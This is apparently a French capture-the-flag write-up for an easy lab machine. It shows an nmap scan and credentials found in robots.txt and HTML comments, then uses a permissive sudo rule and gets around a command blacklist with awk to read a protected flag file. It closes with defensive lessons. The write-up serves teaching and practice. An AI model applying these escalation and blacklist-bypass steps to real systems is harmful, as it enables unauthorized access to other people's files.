<img width="686" height="347" alt="image" src="https://github.com/user-attachments/assets/c51862ae-08a7-4a5c-b2a1-6e9c78cae97d" />

# Challenge H4ck3rz #1

**Difficulté :** Easy
**Objectif :** récupérer `user.txt`
**Catégorie :** FUZZ

## Techniques utilisées

- Connexion VPN au lab
- Reconnaissance réseau (scan de ports)
- Divulgation d'informations via `robots.txt`
- Analyse de code source HTML (revue de code côté client)
- Élévation de privilèges horizontale via une règle `sudo` mal
  configurée
- Contournement d'une liste noire (blacklist) de commandes

## Outils utilisés

- Exegol (environnement de pentest conteneurisé)
- nmap
- curl
- sudo -l
- awk (utilisé pour contourner la blacklist de lecture)


## 1. Initialisation et Scan de la cible

Nous avons démarré le conteneur Exegol et configuré le VPN pour accéder au réseau :

```bash
exegol start BS --vpn "C:\dev\cyber\EPI_Renaud_Baussart.ovpn"
```

Le scan Nmap sur la cible a révélé deux ports ouverts :

```bash
nmap -p- -Pn -oA "$TARGET"_full_ports --min-rate 1000 10.10.0.18
```

Résultat :
* Port 22/tcp : SSH
* Port 80/tcp : HTTP

---

## 2. Reconnaissance Web

L'objectif de ce challenge est de prouver nos compétences en hackant le "42sh" pour trouver le fichier `user.txt`.
Nous avons commencé par tester des chemins classiques directement dans l'URL (`/user.txt`, `/robot.txt`), sans succès.

L'inspection du fichier standard d'indexation `robots.txt` a révélé un répertoire caché par l'administrateur :

```bash
curl [http://10.10.0.18/robots.txt](http://10.10.0.18/robots.txt)
```

Résultat :
```text
User-agent: *
Disallow: /1337_53CR37_l41r
```

---

## 3. Fouille des répertoires et découverte d'identifiants

Nous avons inspecté le répertoire caché trouvé à l'étape précédente :

```bash
curl http://10.10.0.18/1337_53CR37_l41r/
```

En analysant le code source HTML renvoyé, nous avons trouvé un mot de passe en clair laissé dans un paragraphe `<p>` :

```text
Just in case I forgot, password to my super future 42sh: 8ES7_SHeLL_Ev4H
```

Une tentative de brute-force des répertoires avec `gobuster` sur ce chemin a généré de nombreuses erreurs de connexion (probablement une protection réseau, un blocage serveur ou une instabilité), mais a tout de même confirmé la présence d'un fichier `index.html`.

Ensuite, en inspectant le code source de la page d'accueil à la racine du serveur (sur la nouvelle IP attribuée) :

```bash
curl [http://10.10.0.20/](http://10.10.0.20/)
```

Nous avons découvert un commentaire HTML caché par le développeur à la fin du fichier :

```html
<!--
  STOP READING if you're not me!

  Remember username: d4rk_T1t0u4N
-->
```

---

## 4. Synthèse des informations

Grâce à la reconnaissance web de base (fouille du code source et du robots.txt), nous avons pu assembler des identifiants valides :
* **Nom d'utilisateur :** `d4rk_T1t0u4N`
* **Mot de passe :** `8ES7_SHeLL_Ev4H`

---

## 5. Vérification des droits sudo

Nous avons vérifié les privilèges de notre utilisateur courant (qui s'avère être `www-data` suite à l'exploitation web précédente) :

```bash
sudo -l
```

Résultat :

```text
Matching Defaults entries for www-data on h4xx0r_pc:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin,
    use_pty

User www-data may run the following commands on h4xx0r_pc:
    (titouan) NOPASSWD: ALL
```

Cette règle indique que `www-data` peut exécuter n'importe quelle commande en tant que `titouan`, sans nécessiter de mot de passe. Cela nous offre une voie directe d'élévation de privilèges horizontale.

---

## 6. Inspection du dossier personnel de `titouan`

Nous avons listé le contenu du répertoire de l'utilisateur cible :

```bash
sudo -u titouan ls -la /home/titouan
```

Résultat :

```text
total 1300
drwx------ 1 titouan titouan    4096 Aug 27 09:35 .
drwxr-xr-x 1 root    root       4096 Aug 27 09:35 ..
-rw-r--r-- 1 titouan titouan     220 May  9 11:07 .bash_logout
-rw-r--r-- 1 titouan titouan    3526 May  9 11:07 .bashrc
-rw-r--r-- 1 titouan titouan     807 May  9 11:07 .profile
-rwsrwsrwt 1 root    root    1298416 Aug 27 09:35 42sh
-r-------- 1 titouan titouan      30 Jul 23 13:42 user.txt
```

Le fichier de flag `user.txt` est présent, avec des permissions très restrictives (`-r--------`), ce qui signifie qu'il n'est lisible que par son propriétaire, `titouan`. 
Nous remarquons aussi un exécutable `42sh` possédant les droits SUID root, ce qui constituera sûrement la prochaine cible.

---

## 7. Première tentative de lecture du flag et détection de filtre

Nous avons essayé de lire le fichier en exécutant la commande `head` via sudo :

```bash
sudo -u titouan head /home/titouan/user.txt
```

Résultat :

```text
Command contain some forbidden keywords. Disabled to prevent dirty hackers, never too cautious
```

Une liste noire (blacklist) est en place sur la machine. L'utilisation de certains mots-clés classiques comme `head` (ou probablement `cat`) est interceptée et bloquée.

---

## 8. Contournement de la blacklist avec `awk`

Pour contourner le filtre bloquant les commandes de lecture standards, nous avons utilisé `awk`, un outil de manipulation de texte plus complexe souvent oublié des listes noires basiques :

```bash
sudo -u titouan awk '{print}' /home/titouan/user.txt
```

Cette commande indique à `awk` d'afficher (`print`) chaque ligne du fichier ciblé.

Résultat :

```text
{EPI-masked-flag}
```

Le filtre a été contourné avec succès, dévoilant le flag utilisateur.

# Chaîne complète d'exploitation

```text
Nmap (Découverte port 80)
 ↓
Lecture de /robots.txt
 ↓
Découverte du répertoire caché /1337_53CR37_l41r
 ↓
Mot de passe en clair dans le HTML (8ES7_SHeLL_Ev4H)
 ↓
Nom d'utilisateur dans un commentaire HTML (d4rk_T1t0u4N)
 ↓
Accès initial (utilisateur www-data)
 ↓
sudo -l (droits NOPASSWD: ALL vers l'utilisateur titouan)
 ↓
Blacklist sur les commandes de lecture (head bloqué)
 ↓
Contournement de la blacklist avec awk
 ↓
Lecture de /home/titouan/user.txt
 ↓
Flag utilisateur
```

# Conclusion

* **Divulgation d'informations via `robots.txt`** : L'utilisation de ce fichier pour cacher des répertoires d'administration (`/1337_53CR37_l41r`) indique exactement aux attaquants où chercher.
* **Fuite de données sensibles dans le code source** : Laisser des mots de passe en clair dans les paragraphes et des identifiants dans les commentaires HTML (qui sont envoyés au client) compromet directement l'accès.
* **Configuration Sudo trop permissive** : Autoriser l'utilisateur de service web `www-data` à exécuter n'importe quelle commande (`ALL`) en tant que `titouan` sans mot de passe permet une élévation de privilèges horizontale immédiate.
* **Liste noire (Blacklist) inefficace** : Le mécanisme de défense implémenté pour bloquer la lecture de fichiers se base sur une simple liste de mots-clés (`head`, probablement `cat`). Cette approche est fondamentalement faible car elle oublie de nombreux utilitaires natifs de Linux capables de lire du texte, comme `awk`, `sed`, ou `tail`.
